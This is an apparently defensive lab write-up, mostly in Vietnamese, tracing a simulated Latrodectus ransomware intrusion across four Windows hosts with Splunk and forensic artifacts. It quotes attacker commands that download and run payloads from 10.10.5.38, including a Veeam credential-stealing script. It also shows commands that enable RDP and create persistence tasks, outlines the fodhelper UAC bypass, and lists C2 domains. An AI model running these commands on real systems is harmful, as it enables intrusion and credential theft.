# Latrodectus – LunarSpider

## Scenario

On October 16, 2025, CorpLocal’s security team spotted a single workstation acting up, followed by a ransom note and proof of massive data theft. What began as one user visiting a malicious site exploded into a full domain takeover: silent process injections, credential harvesting, lightning-fast lateral movement, and a final data haul before the attackers vanished.

Welcome to the Latrodectus – LunarSpider lab! Step into the shoes of an elite threat hunter and dismantle a real-world intrusion by the Latrodectus malware. Starting with a drive-by compromise on MS01, they used living-off-the-land binaries, custom DLL beacons, stolen domain accounts, and tools to exfiltrate data from DC01, BS, and FS.

**Splunk Credentials:**

- User: **`student`**
- Password: **`CyDefStudent`**

#### **Network Diagram:**

- Below is a network infrastructure diagram, showing key systems and segments.

![image.png](image.png)

Your job: use Splunk SIEM logs and disk triage images from four compromised hosts to trace every move. Master real-world techniques like process injection, credential dumping, and lateral movement via custom named pipes, while mapping the five C2 servers used by the attacker throughout the campaign.

## Questions

### Scoping

#### **Q1:** The investigation began by detecting a ransomware note created post-attack. What is the full name of the ransomware note file?

```jsx
EventCode=11 source=*Sysmon* *.txt* OR *.html* OR *.pdf* NOT *cache*
| table _time file_name
```

![image.png](image%201.png)

→ `C:\Users\Administrator\Desktop\README_RESTORE_Lunar_Spider.txt` được tạo trên `DC01` , image là `rundll32.exe` , user `SYSTEM` vào `2025-10-16 14:59:58`

#### **Q2:** Ransomware notes often include a hidden service URL for victim communication. What is the full Tor hidden-service URL provided in the ransom note for contacting the attackers?

Đọc file trong artifact của DC01: 

```jsx
C:\Users\Administrator\Desktop\Start Here\Artifacts\DC01\uploads\auto\C%3A\Users\Administrator\Desktop\Desktop
```

![image.png](image%202.png)

```jsx
Your system has been compromised and data exfiltrated.

All your files and sensitive data have been copied from your systems.

To prevent publication of this information:

    Access the secure portal: http://latrodectus5zxwbhswbisc42o2q2i54vdulyvtqqbudqousisjgc7j7yd.onion/ 

    Follow the instructions provided

    This must be completed within 72 hours

Failure to comply will result in public release of all exfiltrated data.
```

→ [`http://latrodectus5zxwbhswbisc42o2q2i54vdulyvtqqbudqousisjgc7j7yd.onion/`](http://latrodectus5zxwbhswbisc42o2q2i54vdulyvtqqbudqousisjgc7j7yd.onion/) 

- Tên miền `.onion`: Không nằm trên DNS thông thường (như `.com`, `.vn`) và không thể mở bằng trình duyệt thường mà cần kết nối qua mạng/trình duyệt Tor.
- Địa chỉ `.onion` được tạo bằng mật mã (thường gắn với khóa công khai của dịch vụ ẩn) và lưu lượng đi qua nhiều lớp mã hóa/nút trung gian, giúp kẻ tấn công che giấu vị trí máy chủ thực sự.
- Các URL này thường không xuất hiện trên công cụ tìm kiếm thông thường mà được nhúng trong file mã độc, kịch bản tấn công, hoặc chia sẻ trong các kênh/diễn đàn kín.

Trích xuất MFT và USN Journal trong DC01 sau đó đọc file `.csv` bằng TimeLine Explorer

```jsx
$output = 'C:\Users\Administrator\Desktop\Start Here\Artifacts\DC01\MFTECmd_Output'
New-Item -ItemType Directory -Force -Path $output
```

```jsx
MFTECmd.exe -f 'C:\Users\Administrator\Desktop\Start Here\Artifacts\DC01\uploads\ntfs\%5C%5C.%5CC%3A\$MFT' --csv $output --csvf DC01_MFT.csv
```

```jsx
MFTECmd.exe -f 'C:\Users\Administrator\Desktop\Start Here\Artifacts\DC01\uploads\ntfs\%5C%5C.%5CC%3A\$Extend\$UsnJrnl%3A$J' --csv $output --csvf DC01_USN.csv
```

### Initial Access

#### **Q3:** To identify the point of initial access, we need to investigate whether any user visited a malicious website that served as the entry vector for the attacker and triggered the infection within the environment. What is the full URL of the malicious website visited by the user?

Dùng Hindsight để parse timeline browser của artifacts các máy:

Đầu tiên là parse timeline của user `c.billy` trên máy `MS01` :

```jsx
C:\Users\Administrator\Desktop\Start Here\Artifacts\MS01\C\Users\c.billy\AppData\Local\Google\Chrome\User Data\Default
```

![image.png](image%203.png)

![image.png](image%204.png)

Filter theo url thì tìm được một địa chỉ http:

→ [`http://grupotefex.com/forms-pubs/about-form-w-2/`](http://grupotefex.com/forms-pubs/about-form-w-2/)

![image.png](image%205.png)

#### **Q4:** After identifying the malicious website visited by the user, we need to determine the exact time of access to establish the infection's starting point. What is the precise UTC timestamp when the victim user accessed the malicious website?

→ `2025-10-16 11:32`

#### **Q5:** After accessing the malicious website identified in Q3, the victim downloaded a malicious file as part of the compromise. What is the name of the malicious file downloaded by the victim following the website visit?

Tìm Sysmon ID 15:

```jsx
EventCode=15 source=*Sysmon* host=MS01
| table _time process_name TargetFilename
```

![image.png](image%206.png)

→ `Form_W-9_Ver-i40_53b043910-86g91352u7972-6795q3.js`

### Execution & First C2

#### **Q6:** After the victim clicked on the malicious file downloaded in Q5, a subsequent file was downloaded and executed as part of the infection chain. What is the full path of the file downloaded and executed following the interaction with the JavaScript file?

JavaScript files thường gọi đến tiến trình WScript.

WScript (Windows Script Host – WSH) là môi trường thực thi script được tích hợp trong Windows, cho phép chạy các script như VBScript (`.vbs`) và JScript (`.js`) mà không cần mở trình duyệt hay ứng dụng lập trình riêng.

```jsx
EventCode=1 source=*Sysmon* host=MS01 *wscript.exe*
```

![image.png](image%207.png)

![image.png](image%208.png)

→ C:\Users\c.billy\AppData\Roaming\BST.msi 

Điểm đáng chú ý: BST.msi từng xuất hiện trong một chiến dịch malware, trong chiến dịch này:

- Người dùng bị dụ tải file JavaScript giả dạng biểu mẫu thuế W-2.
- JavaScript tải BST.msi từ 85.208.108[.]63.
- MSI cài DLL độc hại vào AppData\Roaming.
- DLL được sử dụng để triển khai Brute Ratel Badger (BRC4).
- Sau đó, chiến dịch tiếp tục triển khai Latrodectus (Bối cảnh lab hiện tại), một malware loader/backdoor.

#### **Q7:** Following the execution of the file identified in Q6, a DLL file was downloaded and executed to complete the infection chain. Determining the name and location of this DLL file is crucial to understanding the final payload deployed by the attacker. What is the name of the DLL file downloaded and executed after the MSI installation?

```jsx
source=*Sysmon* host=MS01 EventCode=1 *dll32* 
| table _time CommandLine ParentCommandLine
```

![image.png](image%209.png)

| 2025-10-16 11:35:33 | rundll32.exe  C:\Users\C3BE7~1.BIL\AppData\Local\Temp\\upfilles.dll,Start | rundll32.exe  C:\Users\C3BE7~1.BIL\AppData\Local\Temp\\upfilles.dll,Start |
| --- | --- | --- |
| 2025-10-16 11:35:33 | rundll32.exe  C:\Users\C3BE7~1.BIL\AppData\Local\Temp\\upfilles.dll,Start | C:\Windows\system32\cmd.exe /c rundll32.exe C:\Users\C3BE7~1.BIL\AppData\Local\Temp\\upfilles.dll,Start |
| 2025-10-16 11:35:33 | C:\Windows\system32\cmd.exe /c rundll32.exe C:\Users\C3BE7~1.BIL\AppData\Local\Temp\\upfilles.dll,Start | C:\Users\C3BE7~1.BIL\AppData\Local\Temp\MW-e929c9d4-1f9e-4c5e-9b90-130b9ef42a52\files\BST.exe /S |

`upfilles.dll` không phải là tệp thư viện hợp lệ của Windows mà được ghi nhận là một mẫu mã độc (malware) thuộc dòng `BazaLoader / Latrodectus` trên cơ sở dữ liệu phân tích mối đe dọa MalwareBazaar. Được biết có khả năng `process injection` vào `explorer.exe` .

![image.png](image%2010.png)

**Q8:** After the DLL file from Q7 was executed, an outbound network connection occurred, indicating communication with a command-and-control (C2) server. What is the FQDN of the C2 server associated with the outbound connection?

```jsx
source=*Sysmon* host=MS01 EventCode=3 *dll32* earliest="10/16/2025:11:35:33"
| reverse
```

![image.png](image%2011.png)

Hơn 8000 kết nối tới `3.79.193.181:8080` với `image=Rundll32.exe` 

Pivot bằng ProcessGUID của kết nối này ta tìm được dns query của ip này:

```jsx
source=*Sysmon* host=MS01 EventCode=22 {c73af8d8-d885-68f0-6a08-000000005200}	
```

![image.png](image%2012.png)

→ [`boriz400.com`](http://boriz400.com/)	

![image.png](image%2013.png)

### Process Injection

#### **Q9:** After gaining initial access on the first compromised host, the attacker likely injected code into a legitimate process to evade detection. Identifying the target process of this injection is key to understanding the evasion tactics employed. What process was the attacker injected into on the first compromised host?

Tìm Sysmon ID 8 (CreateRemoteThread):

![image.png](image%2014.png)

→ `explorer.exe`

#### **Q10:** After gaining initial access to the domain server, the attacker likely injected code into a legitimate process to maintain stealth and escalate control. It's important to identify the target process of this injection to understand the attacker’s next step. What process was the attacker injected into after accessing the domain server?

![image.png](image%2015.png)

→ `dfsrs.exe` là tiến trình hệ thống hợp pháp của Microsoft dùng cho dịch vụ Distributed File System Replication (DFSR) - tính năng sao chép và đồng bộ tệp/thư mục giữa các máy chủ Windows.

#### **Q11:** The attacker injected into legitimate processes after gaining initial access on the backup server to maintain stealth or escalate privileges. Identifying the two legitimate processes targeted by the attacker is crucial to understanding their post-access strategy. What are the two legitimate processes the attacker injected into after getting access to the backup server?

![image.png](image%2016.png)

→ `dllhost.exe, svchost.exe` đều là các tiến trình hệ thống cốt lõi (Host Processes) của Windows, đóng vai trò làm môi trường trung gian để thực thi các thư viện liên kết động (`.dll`) vì tệp DLL không thể tự chạy độc lập.

#### **Q12:** The attacker injected into a legitimate process to blend in and evade detection after gaining initial access to the files server. What legitimate process did the attacker inject into after getting initial access to the files server?

![image.png](image%2017.png)

→ `spoolsv.exe` là tệp thực thi của dịch vụ Print Spooler trên hệ điều hành Windows, giúp quản lý và lưu tạm các lệnh in trước khi gửi tới máy in.

### Privilege Escalation

#### **Q13:** After gaining a foothold on the first compromised host, the attacker employed a UAC bypass technique using a protocol handler and an auto-elevated binary to escalate privileges. What protocol handler was abused to bypass UAC, and what auto-elevated binary was executed by the attacker to invoke it?

Ta sẽ tìm các process liên quan tới các tiến trình LOLBIN trong windows thường bị attacker lợi dụng để thực hiện kỹ thuật UAC bypass:

```jsx
source=*Sysmon* EventCode=1 fodhelper.exe OR eventvwr.exe OR cmstp.exe
| table _time CommandLine ParentCommandLine
```

![image.png](image%2018.png)

`fodhelper.exe` được sử dụng để khởi chạy PowerShell với quyền cao, sau đó tải và thực thi một executable khác tên `sys.exe` 

```jsx
cmd.exe" /c powershell -ExecutionPolicy Bypass -nop -w hidden -c "Invoke-WebRequest -Uri http://10.10.5.38:11664/sys.exe -OutFile $env:TEMP\sys.exe; Start-Process $env:TEMP\sys.exe	
```

`fodhelper.exe` là Windows binary hợp pháp, được Microsoft ký số và có cơ chế Auto-Elevation.

Malware có thể lợi dụng cơ chế này bằng cách:

1. Tạo hoặc chỉnh sửa Registry key dưới:
    
    ```
    HKCU\Software\Classes\ms-settings\Shell\Open\command
    ```
    
2. Đặt command độc hại làm giá trị mặc định.
3. Khởi chạy `fodhelper.exe`.
4. Windows xử lý command thông qua cơ chế auto-elevation.
5. Payload được thực thi với quyền Administrator mà không cần người dùng xác nhận UAC trong một số điều kiện.

→ `ms-settings, fodhelper.exe`

#### **Q14:** After successfully bypassing UAC using the technique identified in Q13, the attacker likely injected code into a privileged process to further escalate their control. Identifying the target process of this injection is key to understanding the attacker’s next move in the privilege escalation chain. What process was the attacker injected into after bypassing UAC?

```jsx
source=*Sysmon* EventCode=8 host=MS01 *sys.exe*
| table SourceImage TargetImage
```

![image.png](image%2019.png)

`sys.exe` injec vào process `winlogon.exe` là tiến trình hệ thống cốt lõi của Windows, chịu trách nhiệm quản lý các thao tác đăng nhập, đăng xuất, khóa màn hình và khởi tạo phiên làm việc của người dùng.

### Persistence

#### **Q15:** The attacker executed commands to establish persistence on the first compromised host. What value name was added to the registry by the attacker following the reconnaissance phase?

| Event ID | Ý nghĩa |
| --- | --- |
| 12 | Registry object created/deleted |
| 13 | Registry value set |
| 14 | Registry key/value renamed |

```jsx
source=*Sysmon* *CurrentVersion\\Run* EventCode=13
| table TargetObject
```

![image.png](image%2020.png)

![image.png](image%2021.png)

![image.png](image%2022.png)

Attacker sử dụng `reg.exe` để thiết lập Registry Run Key:

- Value name `WinCoreSvc` được đặt tên giống một Windows service nhằm ngụy trang.
- Value data gọi `rundll32.exe` để thực thi `upfiles.dll`.
- Registry Run Key giúp payload được gọi khi cơ chế đăng nhập tương ứng kích hoạt.

#### **Q16:** The attacker created a scheduled task on the domain server to ensure persistence or execute additional payloads. What is the name of the scheduled task created by the attacker on the domain server?

```jsx
source=*Sysmon* EventCode=1 CommandLine=*schtasks*
| table _time host CommandLine ParentCommandLine
```

![image.png](image%2023.png)

```
schtasks /create /tn SchedulerLsass /tr C:\ProgramData\USOShared\lsassa.exe /sc onstart
```

```
C:\Windows\system32\DFSRs.exe
    └── powershell -nop -w hidden
          └── schtasks.exe
```

`lsassa.exe` có tên gần giống `lsass.exe`, có thể nhằm ngụy trang, parent chính là process `DFSRs.exe` đã bị process injection trước đó.

#### Q17: The attacker edited an XML file and uploaded it to the backup server to create a multiaction task, leveraging scheduled task manipulation for persistence or execution. Identifying the XML file uploaded by the attacker is key to understanding their method of task configuration. What is the name of the XML file uploaded by the attacker to the backup server to create a multiaction task?

![image.png](image%2024.png)

```
schtasks /create /tn "\Microsoft\Windows\Work Folders\Work Folders Logon Synchronization" /xml tsk.xml
```

Attacker sử dụng tham số `/xml tsk.xml` để import cấu hình Scheduled Task từ file XML.

File này được dùng để tạo lại task với tên giả dạng Windows Work Folders, có khả năng chứa nhiều action.

→ `tsk.xml`

#### **Q18:** The attacker used a WMI-based persistence technique to maintain access on the files server, creating a mechanism triggered by a legitimate process. Determining the filter name they created and the legitimate process that triggers it is essential to understanding this persistence method. What is the filter name created by the attacker, and which legitimate process triggers it?

```jsx
source=*Sysmon* EventCode IN (19, 20, 21)
```

![image.png](image%2025.png)

Payload là `C:\\ProgramData\\USOPrivate\\UpdateStore\\sihost.exe`

→ `INFilter, chrome.exe`

### Discovery

#### **Q19:** After injecting into a privileged process on the first host, the attacker uploaded a reconnaissance tool and executed multiple commands to enumerate the Active Directory environment. Focusing on the command related to domain trusts, what specific command did the attacker execute using this tool to dump trust information on the compromised host? (Note: Decode any HTML entities in the command for clarity.)

```jsx
source=*Sysmon* EventCode=1 *nltest* *trust*
| table _time CommandLine ParentCommandLine
```

![image.png](image%2026.png)

→ `AdFind.exe -gcb -sc trustdmp > ad_trustdmp.txt` 

`-sc trustdmp` có chức năng dump trust objects; `-gcb` cho phép full forest search.

```jsx
adflogs/
├── domain.local_ad_users.txt
├── domain.local_ad_computers.txt
├── domain.local_ad_ous.txt
├── domain.local_ad_subnets.txt
└── domain.local_ad_group.txt
```

#### **Q20:** After injecting into a legitimate process on the domain server, the attacker utilized an automated reconnaissance tool, saved the data to a folder, and then compressed it into a zip file. What is the full path of the zip file created on the domain server?

```jsx
source=*Sysmon* EventCode=11 *.zip*
| reverse
| table _time, TargetFilename Image
```

![image.png](image%2027.png)

→ `C:\Users\Public\adflogs.zip`

#### **Q21:** The attacker uploaded a tool to perform network scanning within the compromised network. What is the full path of the network scanning tool uploaded by the attacker on the domain server?

Tìm ID 11 với Image là process `DFSRs.exe` đã bị injection trước đó:

```jsx
EventCode=11 Image=*DFSRs.exe*
| table _time host TargetFilename Image
```

![image.png](image%2028.png)

`rustscan.exe` là công cụ quét port tốc độ cao viết bằng ngôn ngữ Rust.

→ `C:\Windows\bcastdvr\rustscan.exe`

#### **Q22:** After gaining a foothold, the attacker likely executed a command to enumerate the logical drives on the remote domain controller to gather information about available storage devices and potential data locations. What command did the attacker execute to list the logical disks on the DC01?

```jsx
EventCode=1 host=MS01 CommandLine= *DC01*
| table CommandLine ParentCommandLine
```

![image.png](image%2029.png)

Thông qua process `winlogon.exe` đã bị inject trước đó, attacker thực hiện lệnh `wmic /node:DC01 logicaldisk list brief` từ máy MS01.

### Defense Evasion

#### **Q23:** The attacker modified a registry value on the domain server to enable Remote Desktop, facilitating potential remote access or lateral movement. What is the registry value modified by the attacker to enable Remote Desktop on the domain server?

```jsx
EventCode=1 host=DC01 Image=*powershell.exe*
| table _time CommandLine ParentCommandLine
```

![image.png](image%2030.png)

Có 2 lệnh powershell đã được encode base64:

```jsx
 Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' 
```

```jsx
PowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }
```

Attacker modify giá trị `fDenyTSConnections` trong FireWall để mở đường remote vào domain server.

#### **Q24:** To move from the domain server to the backup server, the attacker modified the named pipe name, deviating from the C2 framework's default convention for this technique. What is the named pipe name modified by the attacker to facilitate movement to the backup server?

```jsx
EventCode IN (18,17) host=BS NOT Image IN (*updater.exe*, *svchost.exe*)
| table _time EventCode PipeName Image
```

![image.png](image%2031.png)

![image.png](image%2032.png)

Process này có tiến trình cha là `\\BS.corp.local\ADMIN$\0f82629.exe`

→ `\Winsock2\CatalogChangeListener-bb4-0`

#### **Q25:** To move from the backup server to the files server, the attacker modified the named pipe name, deviating from the C2 framework's default convention for this technique. What is the random file name used by the attacker to create the named pipe on the files server?

```jsx
EventCode IN (18,17) host=FS NOT Image IN (*updater.exe*, *svchost.exe*)
| table _time EventCode PipeName Image
```

![image.png](image%2033.png)

→ `2493943.exe`

### Secondary & Tertiary C2

#### **Q26:** After establishing persistence, the attacker uploaded another DLL file to the first compromised machine and subsequently copied it to the domain server. Determining the full path of this DLL file on the first host is essential to trace the lateral movement preparation. What is the full path of the DLL file uploaded to the first compromised host?

```jsx
host="MS01" EventCode=1 CommandLine="*copy*"
| table _time, User, Image, ParentImage, CommandLine
```

![image.png](image%2034.png)

```jsx
C:\Windows\system32\cmd.exe /C copy C:\ProgramData\Microsoft\DiagnosticLogCSP\wscadminui.dll \\10.10.11.155\C$\PerfLogs\wscadminui.dll
```

`10.10.11.155` Ở đây là DC01.

→ `C:\ProgramData\Microsoft\DiagnosticLogCSP\wscadminui.dll`

#### **Q27:** After executing the DLL file from Q26 on the domain server, the attacker established access to a second command-and-control (C2) server under their control. What is the FQDN of the second C2 server accessed by the attacker?

```jsx
host=MS01 EventCode=1 CommandLine=*wscadminui.dll*
| table _time host user CommandLine ParentCommandLine
```

![image.png](image%2035.png)

`wscadminui.dll` được load vào 12:02 trên máy DC01

```jsx
host=DC01 EventCode=3 earliest=10/16/2025:12:02:27
```

![image.png](image%2036.png)

Hơn 6000 lần liên lạc tới `3.73.38.23` với Image=`C:\ProgramData\USOShared\lsassa.exe` và hơn 60000 lần liên lạc tới `63.177.84.251` với Image=`Rundll32.exe`

```jsx
host=DC01 EventCode=22 earliest=10/16/2025:12:02:27 {97C502F8-DF14-68F0-6908-000000009903}
```

![image.png](image%2037.png)

![image.png](image%2038.png)

→ `workspacin.cloud` 

#### **Q28:** The attacker uploaded another beacon to the domain server and executed it, leading to a connection back to a third C2 server. Identifying the domain name used for this third C2 server is essential to mapping the full extent of the attacker's command infrastructure. What is the domain name associated with the third C2 server?

![image.png](image%2039.png)

![image.png](image%2040.png)

![image.png](image%2041.png)

→ [`cloudmeri.com`](http://cloudmeri.com/)

### Credential Access

#### **Q29:** The attacker managed to dump hashes on the first compromised machine to potentially extract credentials for further exploitation. Determining the exact time of this hash dumping activity is crucial to establishing the attack timeline. When did the attacker manage to dump the hashes on the first compromised machine?

Dump hashes thường liên quan tới access vào `lsass.exe` , thử tìm Sysmon ID 10 trên DC01 trước:

```jsx
source=*sysmon* host=MS01 EventCode=10 TargetImage=*lsass.exe*
```

![image.png](image%2042.png)

Phát hiện thấy Beacon thông qua `rundll32.exe` access tới `lsass.exe` với `GrantedAccess=0x1010` vào `2025-10-16 11:56:32`

#### **Q30:** The attacker executed a PowerShell script used for getting and decrypting accounts directly from the Veeam's database, aiming to extract sensitive credentials. What is the name of the PowerShell script executed by the attacker on the backup server?

```jsx
source=*sysmon*  EventCode=1 CommandLine=*.ps1* NOT *EC2*
| table _time host User CommandLine ParentCommandLine
```

![image.png](image%2043.png)

```jsx
powershell -nop -exec bypass IEX (New-Object Net.Webclient).DownloadString('http://10.10.5.38:24003/Veeam-Get-Creds.ps1');
```

Lệnh này chạy dưới Beacon `cron801.dll` trên máy `BS` mà ta chưa được gặp trong lab.

→ `Veeam-Get-Creds.ps1`

### Lateral Movement

#### **Q31:** To move from the first compromised host to the domain server, the attacker used a file typically employed to automate Windows installation, uncovering local admin credentials for the domain server within it. What is the full path to this file?

Câu này đang nói đến Windows Unattended Answer File, thường có tên `Unattend.xml` hoặc `Autounattend.xml`

Đây là file XML dùng để tự động hóa quá trình cài đặt Windows. Nó có thể chứa thông tin tài khoản Administrator và mật khẩu được cấu hình trong quá trình triển khai hệ thống.

```jsx
source=*sysmon* host=MS01 EventCode=1 *Unattend.xml* OR *Autounattend.xml*
```

![image.png](image%2044.png)

→ `C:\Windows\Panther\UnattendGC\Unattend.xml`

#### **Q32:** The attacker used a specific user account to connect to the domain server from the first compromised host, facilitating their lateral movement. Identifying the user employed by the attacker is critical to understanding the authentication method used. What user was used by the attacker to connect to the domain server from the first compromised host?

```jsx
EventCode=4624 LogonType=3 host=DC01 TargetUserName="m.liam"
```

![image.png](image%2045.png)

`m.liam` đăng nhập thành công vào `DC01`  2 lần với IP `10.10.11.126`	là máy `MS01` , lần đầu vào 

`10/16/25 11:53:16.000 AM`

#### **Q33:** The attacker used a specific account to move laterally from the domain server to the backup server, enabling further compromise. What account was used by the attacker to move laterally from the domain server to the backup server?

```jsx
EventCode=4624 host=BS IpAddress="10.10.11.155"
```

![image.png](image%2046.png)

5 lần đăng nhập thành công từ DC01 sang BS với user là `k.henry` , LogonType=3

### Fourth & Fifth C2

#### **Q34:** The attacker uploaded a DLL beacon on the backup server and executed it to establish communication with their infrastructure. What is the full command used by the attacker to execute the DLL beacon on the backup server?

Ở câu 30 ta đã biết Beacon được plan trong BS là `cron801.dll` 

```jsx
EventCode=1 host=BS CommandLine=*cron801.dll*
| table _time User CommandLine ParentCommandLine
```

![image.png](image%2047.png)

→ `rundll32.exe  C:\ProgramData\shimgen\generatedfiles\cron801.dll,Start` , Beacon được load vào `2025-10-16 13:00:29`

#### **Q35:** When the DLL beacon executed from Q33, the backup server made an outbound connection to establish communication with the attacker’s infrastructure. What is the domain name that the backup server connected to after executing the DLL beacon?

```jsx
EventCode=3 host=BS earliest=10/16/2025:13:00:00
```

![image.png](image%2048.png)

`18.195.156.236`, `52.149.199.118`, `52.123.128.14` 

Lấy process `18.195.156.236` chứa nhiều events nhất và pivot sang ID 22:

![image.png](image%2049.png)

![image.png](image%2050.png)

→ [`illoskanawer.com`](http://illoskanawer.com/)

#### **Q36:** After gaining access to the files server, the attacker uploaded another DLL beacon and executed it to establish a connection to their C2 infrastructure. What is the FQDN connected to by the files server after executing the DLL beacon?

```jsx
EventCode=22 host=FS Image=*rundll32.exe*
```

![image.png](image%2051.png)

![image.png](image%2052.png)

→ [`ridiculous-breakpoint-gw.aws-use1.cloud-ara.tyk.io`](http://ridiculous-breakpoint-gw.aws-use1.cloud-ara.tyk.io/)

### Exfiltration

#### **Q37:** The attacker uploaded two scripts to assist in the exfiltration phase on the files server, aiming to extract data from the compromised environment. What are the names of the two scripts uploaded by the attacker to the files server?

Ở câu 12 ta tìm được `spoolsv.exe` đã bị process injected từ Beacon của attacker.

```jsx
EventCode=11 source=*sysmon* host=FS Image=*spoolsv.exe*
| table _time User CommandLine ParentCommandLine TargetFilename
```

![image.png](image%2053.png)

→ `start.vbs, run.bat` , 2 script được drop vào `2025-10-16 14:13:48`

#### **Q38:** The attacker utilized a tool to assist in the exfiltration process, facilitating the transfer of data from the files server. What is the full path to the tool used by the attacker on the files server?

```jsx
EventCode=1 source=*sysmon* host=FS ParentImage=*spoolsv.exe*
| table _time CommandLine ParentCommandLine
```

![image.png](image%2054.png)

Attacker tải về `rclone.exe` để phục vụ cho exfiltration sau đó chuyển tool về `C:\ProgramData\`

→ `C:\ProgramData\rclone.exe`

## Tổng quan Timeline

### 1. Initial Access & Execution – MS01

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| 11:32:30 | User `c.billy` truy cập website độc hại `http://grupotefex.com/forms-pubs/about-form-w-2/`. |
| 11:32:50 | Chrome tải file JavaScript giả dạng biểu mẫu thuế `Form_W-9_Ver-i40_53b043910-86g91352u7972-6795q3.js`. |
| 11:35:27 | `WScript.exe` thực thi JavaScript, khởi chạy `msiexec.exe` để cài đặt `C:\Users\c.billy\AppData\Roaming\BST.msi` ở chế độ silent. |
| 11:35:33 | MSI triển khai `upfilles.dll` vào thư mục Temp và thực thi thông qua `rundll32.exe`, gọi export `Start`. |
| 11:35 trở đi | `rundll32.exe` thiết lập liên lạc với C2 đầu tiên `boriz400.com` (IP `3.79.193.181`). |
| 11:37:55 | Beacon inject code vào process hợp pháp `explorer.exe` để che giấu hoạt động. |

### 2. Privilege Escalation & Credential Access – MS01

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| 11:43:00 | Attacker chỉnh sửa Registry protocol handler `ms-settings` để chuẩn bị UAC bypass. |
| 11:43:44 | Khởi chạy `fodhelper.exe`, lợi dụng cơ chế auto-elevation để bypass UAC. |
| 11:43:45 | PowerShell chạy ở chế độ hidden, tải `sys.exe` từ `10.10.5.38:11664` vào `%TEMP%` và thực thi. |
| 11:45:57 | `sys.exe` inject code vào process `winlogon.exe`. |
| 11:47:03–11:50:28 | Thực hiện reconnaissance bằng `nltest`, `net group` và AdFind để thu thập Domain Controller, Domain Admins và Domain Trusts. |
| 11:53:43 | Tạo Registry Run Key `WinCoreSvc` để duy trì persistence thông qua `rundll32.exe`. |
| 11:56:32 | `rundll32.exe` truy cập `lsass.exe` với `GrantedAccess=0x1010`, dấu hiệu liên quan đến hoạt động credential access/hash dumping. |

### 3. Lateral Movement & Domain Compromise – MS01 → DC01

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| 11:53:16 | Tài khoản `m.liam` đăng nhập thành công vào DC01 từ MS01 (`10.10.11.126`), sử dụng Logon Type 3. |
| Trước/sát 12:02 | Attacker sao chép DLL `wscadminui.dll` từ MS01 sang DC01 qua administrative share `C$`. |
| 12:02 trở đi | DLL Beacon được thực thi trên DC01, thiết lập liên lạc với C2 thứ hai `workspacin.cloud`. |
| Sau đó | Attacker triển khai thêm Beacon và thiết lập liên lạc với C2 thứ ba `cloudmeri.com`. |
| 12:30:50 | `rundll32.exe` inject code vào process `DFSRs.exe` trên DC01. |

### 4. Active Directory Discovery & Persistence – DC01

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| 12:32:46 | `DFSRs.exe` khởi chạy PowerShell, tải PowerView và thực thi `Invoke-ShareFinder -CheckShareAccess` để tìm các network share có thể truy cập. |
| 12:33:30 | AdFind enumerate domain users. |
| 12:34:02 | AdFind enumerate computer accounts. |
| 12:34:06 | AdFind enumerate Organizational Units. |
| 12:34:09 | AdFind enumerate AD subnets. |
| 12:34:26 | AdFind enumerate domain groups. |
| 12:44:23 | Beacon `lsassa.exe` được triển khai/thực thi tại `C:\ProgramData\USOShared\lsassa.exe`. |
| 12:46:50 | Tạo Scheduled Task `SchedulerLsass`, cấu hình thực thi `lsassa.exe` khi hệ thống khởi động. |

### 5. Lateral Movement & Persistence – DC01 → BS

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| 12:52:32 | Tài khoản `k.henry` đăng nhập vào backup server BS từ DC01, sử dụng Logon Type 3. |
| 12:52:34 | Xuất hiện Named Pipe tùy chỉnh `\Winsock2\CatalogChangeListener-bb4-0`, liên quan đến SMB Beacon và quá trình di chuyển sang BS. |
| 13:00:29 | Beacon `cron801.dll` được thực thi trên BS bằng `rundll32.exe`, thiết lập liên lạc với C2 thứ tư `illoskanawer.com`. |
| 13:02:38 | Attacker inject code vào `dllhost.exe`. |
| 13:27:24 | Attacker tiếp tục inject code vào `svchost.exe`. |
| 13:32:09 | Xóa Scheduled Task hợp pháp `Work Folders Logon Synchronization`. |
| 13:32:22–13:33:13 | Tạo lại Scheduled Task cùng tên bằng file cấu hình XML `tsk.xml`, ngụy trang persistence dưới tên task của Windows. |

### 6. Lateral Movement & Persistence – BS → FS

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| Sau khi compromise BS | Attacker tiếp tục sử dụng Named Pipe tùy chỉnh `2493943.exe` để hỗ trợ giao tiếp SMB Beacon và di chuyển sang FS. |
| 13:45:05 | Beacon DLL `C:\Users\Public\sys.dll` được triển khai và thực thi trên FS. |
| Sau 13:45:05 | FS thiết lập liên lạc với C2 thứ năm `ridiculous-breakpoint-gw.aws-use1.cloud-ara.tyk.io`. |
| 13:48:09 | Attacker inject code vào process hợp pháp `spoolsv.exe`. |
| 13:54:15 | Tạo WMI Event Filter `INFilter`, theo dõi sự kiện khởi tạo process `chrome.exe`. |
| 13:54:21 | Tạo WMI Command Line Event Consumer `INConsumer`, cấu hình thực thi `C:\ProgramData\USOPrivate\UpdateStore\sihost.exe`. |
| 13:54:26 | Tạo WMI Filter-to-Consumer Binding, hoàn tất cơ chế WMI Event Subscription Persistence. |

### 7. Exfiltration & Impact – FS / DC01

| Thời gian (UTC) | Hoạt động |
| --- | --- |
| 14:13:48 | Attacker triển khai hai script `start.vbs` và `run.bat` trên FS. |
| 14:27:06 | `spoolsv.exe` khởi chạy `start.vbs`, sau đó kích hoạt `run.bat` để thực hiện quá trình thu thập và truyền dữ liệu. |
| Giai đoạn exfiltration | Tải và triển khai `rclone.exe` tại `C:\ProgramData\rclone.exe`. Sử dụng rclone để sao chép dữ liệu từ ổ C: sang FTP remote `backup`, với các tham số loại trừ nhiều loại file và tăng số luồng truyền dữ liệu. |
| 14:59:58 | Tạo ransomware note `C:\Users\Administrator\Desktop\README_RESTORE_Lunar_Spider.txt` trên DC01, thông báo dữ liệu đã bị đánh cắp và yêu cầu nạn nhân truy cập Tor portal. |

### 8. Tổng hợp C2 Infrastructure

Trong suốt chiến dịch, attacker sử dụng năm C2 infrastructure khác nhau:

| Thứ tự | Host liên quan | C2 Domain |
